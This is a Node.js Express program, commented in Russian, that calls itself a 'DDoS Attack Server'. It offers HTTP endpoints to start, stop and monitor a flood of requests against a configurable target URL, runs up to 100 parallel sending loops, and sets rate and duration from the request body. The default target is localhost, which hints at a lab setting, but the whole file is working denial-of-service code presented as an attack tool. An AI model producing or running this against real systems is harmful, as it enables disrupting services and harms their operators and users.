const express = require('express');
const http = require('http');
const app = express();

const TARGET_URL = process.env.TARGET_URL || 'http://localhost:3000';
const PORT = process.env.PORT || 3001;

let attackActive = false;
let attackConfig = {
  requestsPerSecond: 100,
  duration: 60000, // 60 секунд по умолчанию
  endpoint: '/',
  method: 'GET'
};
let stats = {
  totalRequests: 0,
  successfulRequests: 0,
  failedRequests: 0,
  startTime: null,
  endTime: null
};

app.use(express.json());

// Страница управления
app.get('/', (req, res) => {
  res.json({
    message: 'DDoS Attack Server',
    target: TARGET_URL,
    status: attackActive ? 'ATTACKING' : 'IDLE',
    stats: stats
  });
});

// Начать атаку
app.post('/start', (req, res) => {
  if (attackActive) {
    return res.json({ error: 'Attack already in progress' });
  }

  const body = req.body || {};
  const config = {
    requestsPerSecond: body.requestsPerSecond || attackConfig.requestsPerSecond,
    duration: body.duration || attackConfig.duration,
    endpoint: body.endpoint || attackConfig.endpoint,
    method: body.method || attackConfig.method
  };

  startAttack(config);
  
  res.json({
    message: 'Attack started',
    config: config,
    target: TARGET_URL
  });
});

// Остановить атаку
app.post('/stop', (req, res) => {
  attackActive = false;
  stats.endTime = Date.now();
  res.json({
    message: 'Attack stopped',
    stats: stats
  });
});

// Статистика
app.get('/stats', (req, res) => {
  const duration = stats.endTime 
    ? (stats.endTime - stats.startTime) / 1000
    : (Date.now() - stats.startTime) / 1000 || 0;
  
  const rps = duration > 0 ? (stats.totalRequests / duration).toFixed(2) : 0;

  res.json({
    ...stats,
    duration: duration.toFixed(2),
    requestsPerSecond: rps,
    active: attackActive
  });
});

// Функция отправки запроса
function sendRequest(config) {
  return new Promise((resolve) => {
    const url = new URL(config.endpoint, TARGET_URL);
    const options = {
      hostname: url.hostname,
      port: url.port || (url.protocol === 'https:' ? 443 : 80),
      path: url.pathname + url.search,
      method: config.method,
      timeout: 5000
    };

    const req = http.request(options, (res) => {
      let data = '';
      res.on('data', (chunk) => { data += chunk; });
      res.on('end', () => {
        stats.totalRequests++;
        stats.successfulRequests++;
        resolve({ success: true, statusCode: res.statusCode });
      });
    });

    req.on('error', (error) => {
      stats.totalRequests++;
      stats.failedRequests++;
      resolve({ success: false, error: error.message });
    });

    req.on('timeout', () => {
      req.destroy();
      stats.totalRequests++;
      stats.failedRequests++;
      resolve({ success: false, error: 'Timeout' });
    });

    req.setTimeout(5000);
    req.end();
  });
}

// Запуск атаки
function startAttack(config) {
  attackActive = true;
  attackConfig = config;
  stats = {
    totalRequests: 0,
    successfulRequests: 0,
    failedRequests: 0,
    startTime: Date.now(),
    endTime: null
  };

  const interval = 1000 / config.requestsPerSecond;
  const endTime = Date.now() + config.duration;
  
  console.log(`[${new Date().toISOString()}] Attack started on ${TARGET_URL}${config.endpoint}`);
  console.log(`Requests per second: ${config.requestsPerSecond}`);
  console.log(`Duration: ${config.duration}ms`);

  function attack() {
    if (!attackActive || Date.now() >= endTime) {
      attackActive = false;
      stats.endTime = Date.now();
      console.log(`[${new Date().toISOString()}] Attack stopped`);
      console.log(`Total requests: ${stats.totalRequests}`);
      console.log(`Successful: ${stats.successfulRequests}`);
      console.log(`Failed: ${stats.failedRequests}`);
      return;
    }

    sendRequest(config);
    setTimeout(attack, interval);
  }

  // Запускаем множественные потоки для более интенсивной нагрузки
  const threads = Math.min(config.requestsPerSecond, 100);
  for (let i = 0; i < threads; i++) {
    setTimeout(() => attack(), i * (interval / threads));
  }
}

app.listen(PORT, () => {
  console.log(`DDoS Attack Server running on http://localhost:${PORT}`);
  console.log(`Target: ${TARGET_URL}`);
  console.log(`Use POST /start to begin attack`);
});

